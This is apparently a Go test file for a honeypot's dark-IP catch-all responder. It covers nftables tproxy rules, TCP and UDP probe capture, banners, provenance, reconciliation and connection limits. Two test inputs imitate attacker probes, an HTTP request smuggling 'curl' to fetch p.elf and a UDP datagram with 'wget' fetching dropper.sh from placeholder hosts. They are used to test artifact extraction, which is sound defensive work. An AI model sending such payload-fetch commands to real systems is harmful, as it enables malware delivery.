package darkip

import (
	"bytes"
	"context"
	"io"
	"net"
	"net/netip"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/honeynet/honeynet/internal/agent/protocol"
)

func TestBuildCatchAllNftRulesetStrictDarkIPScope(t *testing.T) {
	v4 := netip.MustParsePrefix("198.51.100.42/32")
	v6 := netip.MustParsePrefix("2001:db8:42::1/128")
	ruleset := buildCatchAllNftRuleset([]netip.Prefix{v4, v6}, 49152, []int{22, 80, 443})

	for _, want := range []string{
		"table inet honeynet_darkip_catchall {}",
		"flush table inet honeynet_darkip_catchall",
		"delete table inet honeynet_darkip_catchall",
		"table inet honeynet_darkip_catchall {",
		"set dark_ips",
		"198.51.100.42/32",
		"set dark_ips6",
		"2001:db8:42::1/128",
		"ip daddr @dark_ips tcp dport != { 22, 443, 80 } meta l4proto tcp tproxy ip to 127.0.0.1:49152 accept",
		"ip6 daddr @dark_ips6 tcp dport != { 22, 443, 80 } meta l4proto tcp tproxy ip6 to [::1]:49152 accept",
		"ip daddr @dark_ips udp dport != { 22, 443, 80 } meta l4proto udp tproxy ip to 127.0.0.1:49152 accept",
		"ip6 daddr @dark_ips6 udp dport != { 22, 443, 80 } meta l4proto udp tproxy ip6 to [::1]:49152 accept",
	} {
		if !strings.Contains(ruleset, want) {
			t.Fatalf("ruleset missing %q:\n%s", want, ruleset)
		}
	}

	if slices.Contains(defaultCatchAllFallbackPorts, 31337) {
		t.Fatalf("defaultCatchAllFallbackPorts must not contain 31337: %v", defaultCatchAllFallbackPorts)
	}

	wantUDPPorts := []int{53, 69, 123, 137, 161, 500, 1900, 5353, 11211, 47808}
	if got := DefaultCatchAllUDPFallbackPorts(); !slices.Equal(got, wantUDPPorts) {
		t.Fatalf("DefaultCatchAllUDPFallbackPorts() = %v, want %v", got, wantUDPPorts)
	}
}

func TestCatchAllResponderHandshakeProbeBannerArtifactsAndShutdown(t *testing.T) {
	dir := t.TempDir()
	fb := &fakeBackend{}
	events := make(chan protocol.Event, 8)

	mgr, err := NewWithBackend(dir, "node-1", fb, func(ev protocol.Event) {
		events <- ev
	}, nil)
	if err != nil {
		t.Fatal(err)
	}
	defer mgr.Shutdown()

	cmd := protocol.DarkIPApply{
		NodeID:   "node-1",
		Revision: 1,
		Leases: []protocol.DarkIPTarget{{
			LeaseID:   "lease-1",
			DomainID:  "dom-1",
			IP:        "198.51.100.42",
			PrefixLen: 32,
			Mode:      protocol.DarkIPModeL3Sinkhole,
		}},
	}
	cfg := CatchAllConfig{
		Enabled:       true,
		Banner:        "220 Service Ready\r\n",
		BindAddress:   "127.0.0.1",
		FallbackPorts: []int{0}, // ephemeral free port
		ReadTimeout:   300 * time.Millisecond,
		MaxProbeBytes: 2048,
	}

	receipt := mgr.ApplyWithCatchAll(context.Background(), cmd, "ref-1", cfg)
	if !receipt.Success {
		t.Fatalf("ApplyWithCatchAll failed: %#v", receipt)
	}
	ports := mgr.CatchAllBoundPorts()
	if len(ports) != 1 || ports[0] == 0 {
		t.Fatalf("CatchAllBoundPorts() = %v, want 1 ephemeral port", ports)
	}

	conn, err := net.DialTimeout("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(ports[0])), time.Second)
	if err != nil {
		t.Fatalf("dial catch-all port: %v", err)
	}
	defer conn.Close()

	probePayload := "GET /stage?cmd=curl+http://198.51.100.99/p.elf HTTP/1.1\r\nHost: 198.51.100.42:9443\r\n\r\n"
	if _, err := io.WriteString(conn, probePayload); err != nil {
		t.Fatal(err)
	}
	if tcpConn, ok := conn.(*net.TCPConn); ok {
		_ = tcpConn.CloseWrite()
	}

	_ = conn.SetReadDeadline(time.Now().Add(2 * time.Second))
	banner, err := io.ReadAll(conn)
	if err != nil {
		t.Fatalf("read banner: %v", err)
	}
	if string(banner) != "220 Service Ready\r\n" {
		t.Fatalf("banner = %q, want %q", string(banner), "220 Service Ready\r\n")
	}

	select {
	case ev := <-events:
		if ev.EventType != DarkIPCatchAllEvent {
			t.Fatalf("EventType = %q, want %q", ev.EventType, DarkIPCatchAllEvent)
		}
		if ev.Src.IP == "" || ev.Dst.IP == "" || ev.Dst.Port != ports[0] {
			t.Fatalf("unexpected endpoints: src=%+v dst=%+v", ev.Src, ev.Dst)
		}
		if ev.Payload["banner_sent"] != true {
			t.Fatalf("expected banner_sent=true: %#v", ev.Payload)
		}
		if ev.Payload["probe_bytes"] != len(probePayload) {
			t.Fatalf("probe_bytes = %v, want %d", ev.Payload["probe_bytes"], len(probePayload))
		}
		arts, ok := ev.Payload["artifacts"].([]map[string]any)
		if !ok || len(arts) == 0 || arts[0]["kind"] != "download_url" {
			t.Fatalf("expected download_url artifact in catch-all probe: %#v", ev.Payload)
		}
	case <-time.After(3 * time.Second):
		t.Fatal("timed out waiting for darkip_catchall_probe event")
	}

	// Disabling catch-all tears down the bound port cleanly.
	receipt2 := mgr.ApplyWithCatchAll(context.Background(), cmd, "ref-2", CatchAllConfig{Enabled: false})
	if !receipt2.Success {
		t.Fatalf("disable catch-all failed: %#v", receipt2)
	}
	if remaining := mgr.CatchAllBoundPorts(); len(remaining) != 0 {
		t.Fatalf("expected 0 bound ports after disable, got %v", remaining)
	}
	if remainingUDP := mgr.CatchAllBoundUDPPorts(); len(remainingUDP) != 0 {
		t.Fatalf("expected 0 bound UDP ports after disable, got %v", remainingUDP)
	}
}

func TestDarkIPCatchAllUDPCapture2KiBBoundingProvenanceAndPortableCapabilities(t *testing.T) {
	dir := t.TempDir()
	// Verify real platform backend truthfully reports DarkIPCatchAllCapability on all OSes.
	realMgr, err := New(dir, "node-real", nil, nil)
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Contains(realMgr.Capabilities(), DarkIPCatchAllCapability) {
		t.Fatalf("expected %s in platform Capabilities(), got %v", DarkIPCatchAllCapability, realMgr.Capabilities())
	}
	realMgr.Shutdown()

	fb := &fakeBackend{}
	events := make(chan protocol.Event, 8)
	mgr, err := NewWithBackend(t.TempDir(), "node-udp", fb, func(ev protocol.Event) {
		events <- ev
	}, nil)
	if err != nil {
		t.Fatal(err)
	}
	defer mgr.Shutdown()

	cmd := protocol.DarkIPApply{
		NodeID:   "node-udp",
		Revision: 1,
		Leases: []protocol.DarkIPTarget{{
			LeaseID:   "lease-udp-1",
			DomainID:  "dom-udp-1",
			IP:        "198.51.100.88",
			PrefixLen: 32,
			Mode:      protocol.DarkIPModeL3Sinkhole,
		}},
	}
	cfg := CatchAllConfig{
		Enabled:          true,
		Banner:           "220 Should Never Reflect On UDP\r\n",
		BindAddress:      "127.0.0.1",
		FallbackPorts:    []int{0},
		UDPFallbackPorts: []int{0},
		ReadTimeout:      400 * time.Millisecond,
		MaxProbeBytes:    2048,
	}
	receipt := mgr.ApplyWithCatchAll(context.Background(), cmd, "ref-udp-1", cfg)
	if !receipt.Success {
		t.Fatalf("ApplyWithCatchAll failed: %#v", receipt)
	}
	udpPorts := mgr.CatchAllBoundUDPPorts()
	if len(udpPorts) != 1 || udpPorts[0] == 0 {
		t.Fatalf("CatchAllBoundUDPPorts() = %v, want 1 ephemeral UDP port", udpPorts)
	}

	uConn, err := net.DialTimeout("udp", net.JoinHostPort("127.0.0.1", strconv.Itoa(udpPorts[0])), time.Second)
	if err != nil {
		t.Fatalf("dial catch-all UDP port: %v", err)
	}
	defer uConn.Close()

	// Send a >2 KiB UDP payload containing a TFTP/HTTP stager URL + padding; verify 2048B cap and deduplication.
	prefix := []byte("SNMP-TRAP wget http://198.51.100.250/dropper.sh ")
	largeDatagram := append(append([]byte(nil), prefix...), bytes.Repeat([]byte("A"), 2600)...)
	if _, err := uConn.Write(largeDatagram); err != nil {
		t.Fatalf("write UDP probe: %v", err)
	}
	// Immediate retransmission from identical 4-tuple within ReadTimeout must be deduplicated.
	_, _ = uConn.Write(largeDatagram)

	select {
	case ev := <-events:
		if ev.EventType != DarkIPCatchAllEvent {
			t.Fatalf("EventType = %q, want %q", ev.EventType, DarkIPCatchAllEvent)
		}
		if ev.Payload["protocol"] != "udp" {
			t.Fatalf("Payload[protocol] = %v, want udp", ev.Payload["protocol"])
		}
		if ev.Payload["banner_sent"] != false {
			t.Fatalf("UDP probe must never send unsolicited amplification banner: %#v", ev.Payload)
		}
		if ev.Payload["probe_bytes"] != 2048 || ev.Payload["truncated"] != true || ev.Payload["datagram_bytes"] != len(largeDatagram) {
			t.Fatalf("expected 2048-byte capped UDP capture, got %#v", ev.Payload)
		}
		prov := protocol.ReadProvenance(ev.Payload, ev.Tags)
		if prov.IngressMode != protocol.IngressDarkIPMigration || prov.LeaseID != "lease-udp-1" || prov.DomainID != "dom-udp-1" || prov.MigratedIP != "198.51.100.88" {
			t.Fatalf("missing darkip_migration provenance on UDP catch-all event: %+v", prov)
		}
		arts, ok := ev.Payload["artifacts"].([]map[string]any)
		if !ok || len(arts) == 0 || arts[0]["kind"] != "download_url" {
			t.Fatalf("expected download_url artifact in UDP probe: %#v", ev.Payload)
		}
	case <-time.After(3 * time.Second):
		t.Fatal("timed out waiting for UDP darkip_catchall_probe event")
	}

	select {
	case dup := <-events:
		t.Fatalf("unexpected duplicate event for identical 4-tuple UDP retransmit: %#v", dup)
	case <-time.After(120 * time.Millisecond):
	}

	// Clean Shutdown tears down both TCP and UDP sockets.
	mgr.Shutdown()
	if len(mgr.CatchAllBoundPorts()) != 0 || len(mgr.CatchAllBoundUDPPorts()) != 0 {
		t.Fatalf("expected 0 bound TCP/UDP ports after Shutdown, got tcp=%v udp=%v", mgr.CatchAllBoundPorts(), mgr.CatchAllBoundUDPPorts())
	}
}

type recordingCatchAllResponder struct {
	mu          sync.Mutex
	calls       []recordingCatchAllCall
	onReconcile func(cfg CatchAllConfig, prefixes []netip.Prefix)
	shutdowns   int
}

type recordingCatchAllCall struct {
	cfg      CatchAllConfig
	prefixes []string
}

func (r *recordingCatchAllResponder) Reconcile(_ context.Context, cfg CatchAllConfig, activePrefixes []netip.Prefix) ([]string, error) {
	if r.onReconcile != nil {
		r.onReconcile(cfg, activePrefixes)
	}
	pfxs := make([]string, 0, len(activePrefixes))
	for _, p := range activePrefixes {
		pfxs = append(pfxs, p.String())
	}
	slices.Sort(pfxs)
	r.mu.Lock()
	r.calls = append(r.calls, recordingCatchAllCall{cfg: cfg, prefixes: pfxs})
	r.mu.Unlock()
	return nil, nil
}

func (r *recordingCatchAllResponder) BoundPorts() []int    { return nil }
func (r *recordingCatchAllResponder) BoundUDPPorts() []int { return nil }
func (r *recordingCatchAllResponder) Shutdown() error {
	r.mu.Lock()
	r.shutdowns++
	r.mu.Unlock()
	return nil
}

func TestManagerReconcilesCatchAllOnConflictYieldAndExpiry(t *testing.T) {
	fb := &fakeBackend{}
	now := time.Unix(1_800_000_000, 0)
	mgr, err := NewWithBackend(t.TempDir(), "node-reconcile", fb, nil, nil)
	if err != nil {
		t.Fatal(err)
	}
	mgr.hostAddrs = func() []netip.Addr { return nil }
	mgr.now = func() time.Time { return now }

	rec := &recordingCatchAllResponder{
		onReconcile: func(_ CatchAllConfig, _ []netip.Prefix) {
			// Must NOT deadlock: Manager.mu must not be held when Reconcile runs!
			_, _ = mgr.Lookup("192.0.2.201")
		},
	}
	mgr.catchAll = rec

	exp := now.Add(30 * time.Second).Unix()
	receipt := mgr.ApplyWithCatchAll(context.Background(), protocol.DarkIPApply{
		NodeID:   "node-reconcile",
		Revision: 1,
		Leases: []protocol.DarkIPTarget{
			{LeaseID: "l-l2", DomainID: "dom-1", IP: "192.0.2.201", PrefixLen: 32, Mode: protocol.DarkIPModeL2Claim, Interface: "eth0", ExpiresAt: &exp},
			{LeaseID: "l-ttl", DomainID: "dom-1", IP: "192.0.2.202", PrefixLen: 32, Mode: protocol.DarkIPModeL3Sinkhole, ExpiresAt: &exp},
		},
	}, "ref-rec-1", CatchAllConfig{Enabled: true, ExcludedPorts: []int{22, 8080}})
	if !receipt.Success {
		t.Fatalf("ApplyWithCatchAll failed: %+v", receipt)
	}

	// Trigger async L2 conflict yield on 192.0.2.201 -> Reconcile must run immediately with only .202!
	fb.mu.Lock()
	yieldFn := fb.l2YieldTrigger["l-l2"]
	fb.mu.Unlock()
	yieldFn("02:00:5e:aa:bb:cc", "arp_probe", 5*time.Millisecond)
	// Duplicate yield should not trigger an extra Reconcile.
	yieldFn("02:00:5e:aa:bb:cc", "arp_probe", 5*time.Millisecond)

	// Advance clock past TTL -> reapExpired must immediately Reconcile with empty prefixes!
	now = now.Add(31 * time.Second)
	mgr.reapExpired()

	rec.mu.Lock()
	calls := append([]recordingCatchAllCall(nil), rec.calls...)
	rec.mu.Unlock()
	if len(calls) != 3 {
		t.Fatalf("expected 3 Reconcile calls (apply, yield, expiry), got %d: %+v", len(calls), calls)
	}
	if !slices.Equal(calls[0].prefixes, []string{"192.0.2.201/32", "192.0.2.202/32"}) {
		t.Fatalf("call[0] prefixes = %v", calls[0].prefixes)
	}
	if !slices.Equal(calls[1].prefixes, []string{"192.0.2.202/32"}) || !calls[1].cfg.Enabled || !slices.Equal(calls[1].cfg.ExcludedPorts, []int{22, 8080}) {
		t.Fatalf("call[1] after yield = %+v", calls[1])
	}
	if len(calls[2].prefixes) != 0 {
		t.Fatalf("call[2] after expiry = %+v, want empty prefixes", calls[2])
	}

	mgr.Shutdown()
	_, _ = mgr.reconcileCatchAll(context.Background())
	rec.mu.Lock()
	postShutdownCalls := len(rec.calls)
	shutdowns := rec.shutdowns
	rec.mu.Unlock()
	if postShutdownCalls != 3 || shutdowns != 1 {
		t.Fatalf("expected no Reconcile after Shutdown: calls=%d shutdowns=%d", postShutdownCalls, shutdowns)
	}
}

func TestCatchAllConnSemaphoreBoundsConcurrency(t *testing.T) {
	if maxCatchAllConns != 256 {
		t.Fatalf("maxCatchAllConns = %d, want 256", maxCatchAllConns)
	}
	sem := make(chan struct{}, maxCatchAllConns)
	peers := make([]net.Conn, 0, maxCatchAllConns)
	defer func() {
		for _, p := range peers {
			_ = p.Close()
		}
	}()

	cfg := CatchAllConfig{Enabled: true, ReadTimeout: 2 * time.Second, MaxProbeBytes: 64}
	for i := 0; i < maxCatchAllConns; i++ {
		serverConn, clientConn := net.Pipe()
		peers = append(peers, clientConn)
		if !dispatchCatchAllConn(sem, serverConn, cfg, "", nil, nil) {
			t.Fatalf("connection %d rejected before semaphore saturated", i)
		}
	}
	if len(sem) != maxCatchAllConns {
		t.Fatalf("semaphore occupancy = %d, want %d", len(sem), maxCatchAllConns)
	}

	overflowServer, overflowClient := net.Pipe()
	defer overflowClient.Close()
	if dispatchCatchAllConn(sem, overflowServer, cfg, "", nil, nil) {
		t.Fatal("257th connection should have been rejected immediately when semaphore is full")
	}
	// Rejected connection must be closed immediately.
	_ = overflowClient.SetReadDeadline(time.Now().Add(500 * time.Millisecond))
	buf := make([]byte, 1)
	if _, err := overflowClient.Read(buf); err != io.EOF {
		t.Fatalf("overflow client read err = %v, want io.EOF", err)
	}

	// Closing one held peer releases its slot cleanly.
	_ = peers[0].Close()
	deadline := time.Now().Add(2 * time.Second)
	for len(sem) == maxCatchAllConns && time.Now().Before(deadline) {
		time.Sleep(5 * time.Millisecond)
	}
	if len(sem) >= maxCatchAllConns {
		t.Fatalf("semaphore slot did not release after closing peer: %d/%d", len(sem), maxCatchAllConns)
	}
}

func TestCatchAllTimeoutSentinelJitterAndSeededBanners(t *testing.T) {
	cfg := CatchAllConfig{Enabled: true, MaxProbeBytes: 0, Banner: "ok"}
	listenCfg := cfg.normalizedForListen()
	if listenCfg.ReadTimeout != 0 {
		t.Fatalf("normalizedForListen() overwrote ReadTimeout sentinel: got %v, want 0", listenCfg.ReadTimeout)
	}
	if listenCfg.MaxProbeBytes != defaultCatchAllMaxProbeBytes {
		t.Fatalf("normalizedForListen() MaxProbeBytes = %d, want %d", listenCfg.MaxProbeBytes, defaultCatchAllMaxProbeBytes)
	}
	seenTimeouts := map[time.Duration]bool{}
	for range 20 {
		d := catchAllReadTimeout(listenCfg)
		if d < 250*time.Millisecond || d > 600*time.Millisecond {
			t.Fatalf("jittered read timeout %v out of [250ms, 600ms]", d)
		}
		seenTimeouts[d] = true
	}
	if len(seenTimeouts) < 3 {
		t.Fatalf("expected jittered read timeouts to vary, got only %d distinct values", len(seenTimeouts))
	}

	seenBanners := map[string]bool{}
	for _, seed := range []string{"node-a", "node-b", "node-c", "node-d", "node-e", "node-f", "node-g", "node-h"} {
		b1 := defaultCatchAllReplyForSeed(22, nil, seed)
		b2 := defaultCatchAllReplyForSeed(22, nil, seed)
		if b1 != b2 {
			t.Fatalf("banner for seed %q is not deterministic: %q vs %q", seed, b1, b2)
		}
		if !strings.HasPrefix(b1, "SSH-2.0-") {
			t.Fatalf("unexpected SSH banner %q", b1)
		}
		seenBanners[b1] = true
	}
	if len(seenBanners) < 2 {
		t.Fatalf("expected diversified SSH banners across node seeds, got %v", seenBanners)
	}
}
